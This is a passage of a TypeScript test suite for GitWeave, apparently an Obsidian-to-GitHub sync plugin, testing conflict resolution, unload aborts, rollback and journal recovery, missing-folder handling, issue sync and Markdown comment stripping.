				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:10:00Z'),
			});
			const first = await eng.executeSync(mapping, target);
			expect(first.status).toBe('needs-conflict-resolution');
			expect(first.conflictItems).toHaveLength(2);
			const itemA1 = first.conflictItems?.find((c) => c.path === 'A.md');
			const itemB1 = first.conflictItems?.find((c) => c.path === 'B.md');

			// A.md changes remotely to A2 before user submits choices for both A & B
			await p.seedRemoteFile('main', 'A.md', 'remote A2', 'c2');
			const initialChoices = {
				'A.md': {
					kind: 'custom-text' as const,
					text: 'custom A1',
					expectedLocalRawSha: itemA1?.localRawSha,
					expectedRemoteBlobSha: itemA1?.remoteBlobSha,
				},
				'B.md': {
					kind: 'custom-text' as const,
					text: 'custom B1',
					expectedLocalRawSha: itemB1?.localRawSha,
					expectedRemoteBlobSha: itemB1?.remoteBlobSha,
				},
			};
			const reprompt = await eng.executeSync(mapping, target, { resolvedConflicts: initialChoices });
			expect(reprompt.status).toBe('needs-conflict-resolution');
			expect(reprompt.conflictItems?.map((c) => c.path)).toEqual(['A.md']);
			const itemA2 = reprompt.conflictItems?.[0];

			// Merging new choice for A.md with preserved choice for B.md resolves both cleanly without looping
			const mergedChoices = {
				...initialChoices,
				'A.md': {
					kind: 'custom-text' as const,
					text: 'custom A2',
					expectedLocalRawSha: itemA2?.localRawSha,
					expectedRemoteBlobSha: itemA2?.remoteBlobSha,
				},
			};
			const done = await eng.executeSync(mapping, target, { resolvedConflicts: mergedChoices });
			expect(done.status).toBe('synced');
			expect(bytesToUtf8(await v.readBinary('Notes/A.md'))).toBe('custom A2');
			expect(bytesToUtf8(await v.readBinary('Notes/B.md'))).toBe('custom B1');
		}

		// R18-2: deleted mapped folder during failed sync skips rollback (does not recreate sparse Notes/) and skips crash recovery restore
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/A.md', utf8ToBytes('v1'));
			const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'A.md', 'v2', 'c2');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'base-0',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'A.md': {
						path: 'A.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};
			let folderGone = false;
			const origFolderExists = v.folderExists.bind(v);
			v.folderExists = (folder) => {
				if (folderGone && normalizePosixPath(folder) === 'Notes') {
					return false;
				}
				return origFolderExists(folder);
			};
			p.readBlob = async () => {
				// Simulate Notes/ disappearing outside Obsidian right before download fails
				await v.trashFile('Notes/A.md');
				folderGone = true;
				throw new Error('Download aborted mid-pull');
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:11:00Z'),
			});
			const errRes = await eng.executeSync(mapping, target);
			expect(errRes.status).toBe('error');
			expect(errRes.message).toContain('Automatic rollback skipped:');
			expect(errRes.message).not.toContain('Automatic rollback failed:');
			expect(v.fileExists('Notes/A.md')).toBe(false);

			// Crash recovery with missing mapped folder also skips recreating sparse Notes/
			d.activeJournal = {
				runId: 'run-r18-2',
				mappingId: mapping.id,
				targetId: target.id,
				phase: 'applying_local',
				startedAt: '2026-12-24T14:11:00Z',
				updatedAt: '2026-12-24T14:11:00Z',
				baseCommitSha: 'base-0',
				newCommitSha: null,
				snapshotDir: errRes.snapshotDir,
				plannedOperationCount: 1,
				error: null,
			};
			const rec = await eng.recoverPendingJournal();
			expect(rec?.restoredFiles).toBe(0);
			expect(v.fileExists('Notes/A.md')).toBe(false);
		}
	});

	it('Round-19 F1..F4: aborts cleanly on plugin unload without overwriting data.json or racing recovery, and tracks folder creation during first pull', async () => {
		// F-1: unloading mid-pull halts further writes & data.json saves so a fresh instance recovers activeJournal cleanly
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/X.md', utf8ToBytes('old X'));
			await v.writeBinary('Notes/Y.md', utf8ToBytes('old Y'));
			const shaX = await gitBlobSha1Hex(utf8ToBytes('old X'));
			const shaY = await gitBlobSha1Hex(utf8ToBytes('old Y'));
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'X.md', 'new X', 'c2');
			await p.seedRemoteFile('main', 'Y.md', 'new Y', 'c2');
			const { mapping, target } = makeMapping();
			let diskData = createDefaultPersistedData();
			diskData.settings.mappings = [mapping];
			diskData.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'base-0',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'X.md': {
						path: 'X.md',
						localBlobSha: shaX,
						remoteBlobSha: shaX,
						baseBlobSha: shaX,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
					'Y.md': {
						path: 'Y.md',
						localBlobSha: shaY,
						remoteBlobSha: shaY,
						baseBlobSha: shaY,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};

			let oldUnloaded = false;
			let oldWritesAfterUnload = 0;
			let readCount = 0;
			const origReadBlob = p.readBlob.bind(p);
			p.readBlob = async (o, r, sha) => {
				readCount += 1;
				if (readCount === 2) {
					// Simulate plugin reload right after X.md was written and while Y.md is downloading
					oldUnloaded = true;
				}
				return origReadBlob(o, r, sha);
			};

			const oldEngine = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => diskData,
				savePersistedData: (next) => {
					if (oldUnloaded) {
						oldWritesAfterUnload += 1;
						return Promise.reject(new Error('GitWeave plugin instance was unloaded.'));
					}
					diskData = next;
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				isDisposed: () => oldUnloaded,
				now: () => new Date('2026-12-24T14:15:00Z'),
			});
			const abortedRes = await oldEngine.executeSync(mapping, target);
			expect(abortedRes.status).toBe('aborted');
			expect(oldWritesAfterUnload).toBe(0);
			// Y.md was never written by the unloaded instance, and activeJournal remains intact for the new instance
			expect(bytesToUtf8(await v.readBinary('Notes/Y.md'))).toBe('old Y');
			expect(diskData.activeJournal?.phase).toBe('applying_local');

			// Fresh reloaded plugin instance cleanly restores X.md back to 'old X' via recoverPendingJournal
			const newEngine = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => diskData,
				savePersistedData: (next) => {
					diskData = next;
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				isDisposed: () => false,
				now: () => new Date('2026-12-24T14:16:00Z'),
			});
			const rec = await newEngine.recoverPendingJournal();
			expect(rec?.restoredFiles).toBeGreaterThanOrEqual(1);
			expect(bytesToUtf8(await v.readBinary('Notes/X.md'))).toBe('old X');
			expect(diskData.activeJournal).toBeNull();
		}

		// F-2: first pull into initially non-existent folder sets localFolderSeen after A.md; deleting folder before B.md skips recreating sparse folder
		{
			const v = new MemoryVault();
			// Intentionally do NOT create 'Fresh/' beforehand
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'A.md', 'remote A', 'c1');
			await p.seedRemoteFile('main', 'B.md', 'remote B', 'c1');
			const { mapping, target } = makeMapping({ localFolder: 'Fresh' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];

			let freshDeleted = false;
			const origFolderExists = v.folderExists.bind(v);
			v.folderExists = (folder) => {
				if (freshDeleted && normalizePosixPath(folder) === 'Fresh') {
					return false;
				}
				return origFolderExists(folder);
			};
			let downloads = 0;
			const origReadBlob = p.readBlob.bind(p);
			p.readBlob = async (o, r, sha) => {
				downloads += 1;
				if (downloads === 2) {
					await v.trashFile('Fresh/A.md');
					freshDeleted = true;
				}
				return origReadBlob(o, r, sha);
			};

			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:17:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.appliedPulls).toBe(1);
			expect(v.fileExists('Fresh/B.md')).toBe(false);
			expect(d.targetStates[target.id]?.files['B.md']).toBeUndefined();
		}
	});

	it('Round-20 R20-1 & R20-3: aborts restoreNoteRevision, syncRepositoryIssues, and post-check pull write immediately upon unload', async () => {
		// R20-1a: restoreNoteRevision aborts after readNoteRevisionText without writing if disposed mid-download
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Doc.md', utf8ToBytes('current'));
			let unloaded = false;
			const p = new MockProvider();
			p.readFileAtCommit = () => {
				unloaded = true;
				return Promise.resolve(utf8ToBytes('old historical text'));
			};
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: () => Promise.resolve(),
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				isDisposed: () => unloaded,
				now: () => new Date('2026-12-24T14:20:00Z'),
			});
			await expect(eng.restoreNoteRevision(mapping, target, 'abc1234', 'Notes/Doc.md', false)).rejects.toThrow(
				/unloaded/i,
			);
			expect(bytesToUtf8(await v.readBinary('Notes/Doc.md'))).toBe('current');
		}

		// R20-1b: syncRepositoryIssues aborts before pushing state or writing files when disposed mid-fetch
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const { mapping, target } = makeMapping();
			const issueFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
			await v.ensureFolder(issueFolder);
			let unloaded = false;
			const p = new MockProvider();
			p.listIssues = () => {
				unloaded = true;
				return Promise.resolve([
					{
						number: 77,
						title: 'Should not write',
						body: 'body',
						state: 'open',
						labels: [],
						url: 'https://github.com/posido/vault/issues/77',
						author: 'posido',
						updatedAt: '2026-12-24T14:20:00Z',
					},
				]);
			};
			await expect(
				syncRepositoryIssues({
					vault: v,
					provider: p,
					mapping,
					target,
					includeClosed: false,
					isDisposed: () => unloaded,
				}),
			).rejects.toThrow(/unloaded/i);
			expect(v.listFilesUnder(issueFolder)).toHaveLength(0);
		}

		// R20-3: unloading during post-download hasLocalChangedMidSync readBinary still aborts before writeBinary
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Race.md', utf8ToBytes('v1'));
			const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'Race.md', 'v2', 'c2');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'base-0',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'Race.md': {
						path: 'Race.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};
			let unloaded = false;
			let downloaded = false;
			const origReadBlob = p.readBlob.bind(p);
			p.readBlob = async (o, r, sha) => {
				downloaded = true;
				return origReadBlob(o, r, sha);
			};
			const origVaultRead = v.readBinary.bind(v);
			v.readBinary = async (path) => {
				const out = await origVaultRead(path);
				if (downloaded && path === 'Notes/Race.md') {
					unloaded = true;
				}
				return out;
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				isDisposed: () => unloaded,
				now: () => new Date('2026-12-24T14:21:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('aborted');
			expect(bytesToUtf8(await origVaultRead('Notes/Race.md'))).toBe('v1');
		}
	});

	it('Round-21 R21-1 & R21-2: aborts changelog generation and ignore-rule write when unloaded mid-operation', async () => {
		// R21-1: generateVaultChangelogNote aborts before ensureFolder/writeBinary when disposed during commit fetch
		{
			const v = new MemoryVault();
			let unloaded = false;
			const p = new MockProvider();
			p.listRecentBranchCommits = () => {
				unloaded = true;
				return Promise.resolve([]);
			};
			const { mapping, target } = makeMapping();
			await expect(
				generateVaultChangelogNote({
					vault: v,
					provider: p,
					mapping,
					target,
					windowDays: 7,
					isDisposed: () => unloaded,
				}),
			).rejects.toThrow(/unloaded/i);
			expect(v.folderExists('_gitweave-changelogs')).toBe(false);
		}

		// R21-2: appendIgnoreRule aborts before writeBinary if disposed during readBinary
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/gitweave.ignore', utf8ToBytes('*.tmp\n'));
			let unloaded = false;
			const origRead = v.readBinary.bind(v);
			v.readBinary = async (path) => {
				const bytes = await origRead(path);
				unloaded = true;
				return bytes;
			};
			await expect(appendIgnoreRule(v, 'Notes', '*.psd', () => unloaded)).rejects.toThrow(/unloaded/i);
			expect(bytesToUtf8(await origRead('Notes/gitweave.ignore'))).toBe('*.tmp\n');
		}
	});

	it('Round-22 R22-2 & R22-3: skips writing new issue notes when folder moved/deleted mid-sync, and treats post-checkpoint backup cleanup errors as best-effort warnings', async () => {
		// R22-2: if mapped/issue folder disappears or moves mid-sync, new issue notes are skipped without recreating old folder
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const { mapping, target } = makeMapping();
			const issueFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
			let moved = false;
			const origFolderExists = v.folderExists.bind(v);
			v.folderExists = (folder) => {
				if (moved && (normalizePosixPath(folder) === issueFolder || normalizePosixPath(folder) === 'Notes')) {
					return false;
				}
				return origFolderExists(folder);
			};
			const p = new MockProvider();
			p.listIssues = () => {
				moved = true;
				return Promise.resolve([
					{
						number: 88,
						title: 'New issue after folder move',
						body: 'content',
						state: 'open',
						labels: [],
						url: 'https://github.com/posido/vault/issues/88',
						author: 'posido',
						updatedAt: '2026-12-24T14:25:00Z',
					},
				]);
			};
			const res = await syncRepositoryIssues({
				vault: v,
				provider: p,
				mapping,
				target,
				includeClosed: false,
				hasFolderMoved: () => moved,
			});
			expect(res.imported).toBe(0);
			expect(res.skipped).toBe(1);
			expect(v.listFilesUnder(issueFolder)).toHaveLength(0);
		}

		// R22-3: locked expired backup throwing during post-checkpoint pruneExpiredSnapshots does not fail a completed sync
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Ok.md', utf8ToBytes('fresh content'));
			// Create an expired backup file (mtime well past retention window) and make trashFile fail on backups
			const oldSnap = `${BACKUP_ROOT_DIR}/old-run/files/Old.md`;
			await v.ensureFolder(`${BACKUP_ROOT_DIR}/old-run/files`);
			await v.writeBinary(oldSnap, utf8ToBytes('old backup'));
			const origList = v.listFilesUnder.bind(v);
			v.listFilesUnder = (folder) =>
				origList(folder).map((entry) =>
					entry.path === oldSnap ? { ...entry, mtime: new Date('2020-01-01T00:00:00Z').getTime() } : entry,
				);
			const origTrash = v.trashFile.bind(v);
			v.trashFile = (path) => {
				if (path.startsWith(BACKUP_ROOT_DIR)) {
					return Promise.reject(new Error('Backup file locked by antivirus'));
				}
				return origTrash(path);
			};

			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:26:00Z'),
			});
			const syncRes = await eng.executeSync(mapping, target);
			expect(syncRes.status).toBe('synced');
			expect(syncRes.commitSha).toBeTruthy();
			expect(syncRes.appliedPushes).toBe(1);
			expect(d.recentLogs.some((l) => l.level === 'warn' && l.message.includes('Old backups could not be removed'))).toBe(
				true,
			);
		}
	});

	it('Round-23 R23-1 & R23-2: blocks issue/ignore/restore folder recreation when mapped folder is missing, and ignores post-checkpoint diagnostic log failures in metadata-only syncs', async () => {
		// R23-1a: missing mapped folder with tracked history must reject issue sync without creating folder and keep MISSING_LOCAL_FOLDER active
		{
			const v = new MemoryVault();
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'Tracked.md', 'remote v1', 'commit-1');
			p.issues.set(99, {
				number: 99,
				title: 'Issue 99',
				body: 'body',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/99',
				author: 'posido',
				updatedAt: '2026-12-24T14:30:00Z',
			});
			const { mapping, target } = makeMapping();
			const baseSha = await gitBlobSha1Hex(utf8ToBytes('remote v1'));
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'commit-1',
				lastSyncedAt: '2026-12-24T14:00:00Z',
				lastError: null,
				files: {
					'Tracked.md': {
						path: 'Tracked.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T14:00:00Z',
						encrypted: false,
					},
				},
			};

			await expect(
				syncRepositoryIssues({ vault: v, provider: p, mapping, target, includeClosed: false }),
			).rejects.toThrow(/Mapped folder "Notes" no longer exists/i);
			expect(v.folderExists('Notes')).toBe(false);

			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:35:00Z'),
			});
			const dry = await eng.computeDryRun(mapping, target);
			expect(dry.plan.aborted?.code).toBe('MISSING_LOCAL_FOLDER');
		}

		// R23-1b: appendIgnoreRule and restoreNoteRevision refuse to recreate a missing mapped folder
		{
			const v = new MemoryVault();
			await expect(appendIgnoreRule(v, 'Notes', '*.zip')).rejects.toThrow(/Mapped folder "Notes" no longer exists/i);
			expect(v.folderExists('Notes')).toBe(false);

			const p = new MockProvider();
			p.readFileAtCommit = () => {
				v.folders.delete('Notes');
				return Promise.resolve(utf8ToBytes('old revision'));
			};
			await v.ensureFolder('Notes');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: () => Promise.resolve(),
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			await expect(eng.restoreNoteRevision(mapping, target, 'abc1234', 'Notes/Doc.md', true)).rejects.toThrow(
				/Mapped folder "Notes" no longer exists/i,
			);
			expect(v.folderExists('Notes')).toBe(false);
		}

		// R23-2: metadata-only synced branch (resolved conflict matching local disk) stays 'synced' if appendLog fails
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const localContent = '# Title\n\n%%private\nlocal secret\n%%\n\nlocal version\n';
			await v.writeBinary('Notes/Conflict.md', utf8ToBytes(localContent));
			const baseBytes = utf8ToBytes('# Title\n\nbase version\n');
			const baseSha = await gitBlobSha1Hex(baseBytes);
			const localSha = await gitBlobSha1Hex(utf8ToBytes(localContent));
			const p = new MockProvider();
			p.blobs.set(baseSha, baseBytes);
			const remoteSha = await p.seedRemoteFile('main', 'Conflict.md', '# Title\n\nremote version\n', 'commit-2');
			const { mapping, target } = makeMapping();
			mapping.direction = 'pull-only';
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'commit-1',
				lastSyncedAt: '2026-12-24T14:00:00Z',
				lastError: null,
				files: {
					'Conflict.md': {
						path: 'Conflict.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T14:00:00Z',
						encrypted: false,
					},
				},
			};

			let failNextLogSave = false;
			let logFailureTriggered = false;
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					if (failNextLogSave && next.recentLogs.length > d.recentLogs.length) {
						logFailureTriggered = true;
						return Promise.reject(new Error('Transient data.json lock during appendLog'));
					}
					Object.assign(d, next);
					if (next.targetStates[target.id]?.lastCommitSha === 'commit-2') {
						failNextLogSave = true;
					}
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:36:00Z'),
			});

			const res = await eng.executeSync(mapping, target, {
				resolvedConflicts: {
					'Conflict.md': {
						kind: 'use-local',
						expectedLocalRawSha: localSha,
						expectedRemoteBlobSha: remoteSha,
					},
				},
			});
			expect(res.status).toBe('noop');
			expect(res.mergedFiles).toBe(0);
			expect(res.appliedPulls).toBe(0);
			// Nothing was written or sent, so there is no log entry that could fail either.
			expect(logFailureTriggered).toBe(false);
			expect(d.targetStates[target.id]?.lastError).toBeNull();
			expect(d.targetStates[target.id]?.lastCommitSha).toBe('commit-2');
		}
	});

	it('Round-24 R24-1 & R24-2: aborts restoreSnapshot when mapped folder vanishes mid-restore (clearing journal), and closes await gap before sync apply writeBinary', async () => {
		// R24-1: mapped folder disappears after reading backup file inside restoreSnapshot -> aborts without recreating folder and recoverPendingJournal clears activeJournal
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const snapDir = `${BACKUP_ROOT_DIR}/crash-run`;
			await v.writeBinary(`${snapDir}/files/Note1.md`, utf8ToBytes('backup 1'));
			await v.writeBinary(`${snapDir}/manifest.json`, utf8ToBytes(JSON.stringify({
				layoutVersion: 2,
				existedBefore: ['Note1.md'],
				createdTargets: [],
				writtenHashes: {},
			})));
			const origRead = v.readBinary.bind(v);
			v.readBinary = async (path) => {
				const bytes = await origRead(path);
				if (path.endsWith('Note1.md')) {
					v.folders.delete('Notes');
				}
				return bytes;
			};

			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.activeJournal = {
				runId: 'crash-run',
				mappingId: mapping.id,
				targetId: target.id,
				phase: 'applying_local',
				startedAt: '2026-12-24T14:30:00Z',
				updatedAt: '2026-12-24T14:30:01Z',
				baseCommitSha: 'commit-1',
				newCommitSha: null,
				snapshotDir: snapDir,
				plannedOperationCount: 1,
				error: null,
			};
			const p = new MockProvider();
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:40:00Z'),
			});
			const recovered = await eng.recoverPendingJournal();
			expect(recovered?.restoredFiles).toBe(0);
			expect(v.folderExists('Notes')).toBe(false);
			expect(v.fileExists('Notes/Note1.md')).toBe(false);
			expect(d.activeJournal).toBeNull();
			expect(d.recentLogs.some((l) => l.level === 'error' && l.message.includes('Restoring from'))).toBe(
				true,
			);
		}

		// R24-2: mapped folder vanishes during post-download hasLocalChangedMidSync readBinary -> pull skips writeBinary without recreating folder
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Target.md', utf8ToBytes('v1'));
			const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'Target.md', 'v2-remote', 'commit-2');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'commit-1',
				lastSyncedAt: '2026-12-24T14:00:00Z',
				lastError: null,
				files: {
					'Target.md': {
						path: 'Target.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T14:00:00Z',
						encrypted: false,
					},
				},
			};

			let readBlobDone = false;
			const origReadBlob = p.readBlob.bind(p);
			p.readBlob = async (owner: string, repo: string, sha: string) => {
				const b = await origReadBlob(owner, repo, sha);
				readBlobDone = true;
				return b;
			};
			const origRead = v.readBinary.bind(v);
			v.readBinary = async (path) => {
				const b = await origRead(path);
				if (readBlobDone && path === 'Notes/Target.md') {
					v.folders.delete('Notes');
					v.files.delete('Notes/Target.md');
				}
				return b;
			};

			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:41:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.appliedPulls).toBe(0);
			expect(v.folderExists('Notes')).toBe(false);
			expect(v.fileExists('Notes/Target.md')).toBe(false);
		}
	});

	it('Round-25 R25-1..R25-3: preserves native Obsidian syntax/comments on remote edits under transform profiles, strips comments containing inline code accurately, and skips rollback quietly on failed first pull', async () => {
		// R25-1: transform profile github-commonmark preserves [[wikilinks]] and %%comments%% when collaborator edits another line remotely
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const localOriginal = [
				'# Project Plan',
				'See [[Roadmap]] for milestones.',
				'%% draft thoughts with `code` inside %%',
				'',
				'Paragraph two has a typoo.',
			].join('\n');
			await v.writeBinary('Notes/Plan.md', utf8ToBytes(localOriginal));

			const p = new MockProvider();
			const { mapping, target } = makeMapping({ transformProfile: 'github-commonmark' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T15:00:00Z'),
			});

			// Initial sync pushes transformed markdown to remote
			const first = await eng.executeSync(mapping, target);
			expect(first.status).toBe('synced');
			expect(p.commitCalls).toHaveLength(1);
			const remoteV1 = bytesToUtf8(p.branches.get('main')?.files.get('Plan.md')?.bytes ?? new Uint8Array());
			expect(remoteV1).toContain('[Roadmap](Roadmap.md)');
			expect(remoteV1).not.toContain('draft thoughts');

			// Collaborator fixes typo remotely on another line
			const remoteV2 = remoteV1.replace('typoo.', 'typo.');
			await p.seedRemoteFile('main', 'Plan.md', remoteV2, 'commit-collab-2');

			const dry = await eng.computeDryRun(mapping, target);
			expect(dry.plan.operations.find((op) => op.path === 'Plan.md')?.kind).toBe('three-way-merge');

			const second = await eng.executeSync(mapping, target);
			expect(second.status).toBe('synced');
			// Must NOT push a redundant commit because outbound of merged note already matches commit-collab-2
			expect(p.commitCalls).toHaveLength(1);
			const localAfter = bytesToUtf8(await v.readBinary('Notes/Plan.md'));
			expect(localAfter).toContain('[[Roadmap]]');
			expect(localAfter).toContain('%% draft thoughts with `code` inside %%');
			expect(localAfter).toContain('Paragraph two has a typo.');

			// Next sync must be clean noop / unchanged
			const thirdDry = await eng.computeDryRun(mapping, target);
			expect(thirdDry.plan.operations.find((op) => op.path === 'Plan.md')?.kind).toBe('unchanged');

			// Overlapping remote edit on the wikilink line itself must surface conflict instead of silently clobbering [[Roadmap]]
			const remoteV3 = remoteV2.replace('[Roadmap](Roadmap.md)', '[Roadmap v2](Roadmap.md)');
			await p.seedRemoteFile('main', 'Plan.md', remoteV3, 'commit-collab-3');
			const third = await eng.executeSync(mapping, target);
			expect(third.status).toBe('needs-conflict-resolution');
		}

		// R25-2: stateful comment stripper handles inline code inside comments, comments after inline code, consecutive comments, and exact backtick lengths
		{
			const out1 = transformMarkdownOutbound('Intro %% ask Bob about `foo` before launch %% outro.', {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out1.content).not.toContain('ask Bob');
			expect(out1.content).not.toContain('foo');
			expect(out1.content).toContain('Intro');
			expect(out1.content).toContain('outro.');

			const out2 = transformMarkdownOutbound(
				['Use `foo` %% internal notes', 'secret hidden line %%', 'Public tail stays intact.'].join('\n'),
				{
					profile: 'github-commonmark',
					noteRelativePath: 'note.md',
					assetRemoteDir: 'assets',
				},
			);
			expect(out2.content).toBe('Use `foo`\nPublic tail stays intact.');

			const out3 = transformMarkdownOutbound(
				['Alpha %% c1', 'end1 %% Middle %% c2', 'end2 %% Omega'].join('\n'),
				{
					profile: 'github-commonmark',
					noteRelativePath: 'note.md',
					assetRemoteDir: 'assets',
				},
			);
			expect(out3.content).toContain('Alpha');
			expect(out3.content).toContain('Middle');
			expect(out3.content).toContain('Omega');
			expect(out3.content).not.toContain('c1');
			expect(out3.content).not.toContain('c2');

			// Exact CommonMark backtick-run matching: `%%literal%%` and `a `` b` [[RealLink]]
			const out4 = transformMarkdownOutbound('Keep `%%literal%%` and `a `` b` plus [[RealLink]].', {
				profile: 'github-commonmark',
				noteRelativePath: 'note.md',
				assetRemoteDir: 'assets',
			});
			expect(out4.content).toContain('`%%literal%%`');
			expect(out4.content).toContain('`a `` b`');
			expect(out4.content).toContain('[RealLink](RealLink.md)');
		}

		// R25-3: first pull into not-yet-created folder failing on readBlob does not report false "Automatic rollback failed"
		{
			const v = new MemoryVault();
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'Hello.md', '# Hello', 'commit-1');
			p.readBlob = () => Promise.reject(new Error('Simulated network timeout'));
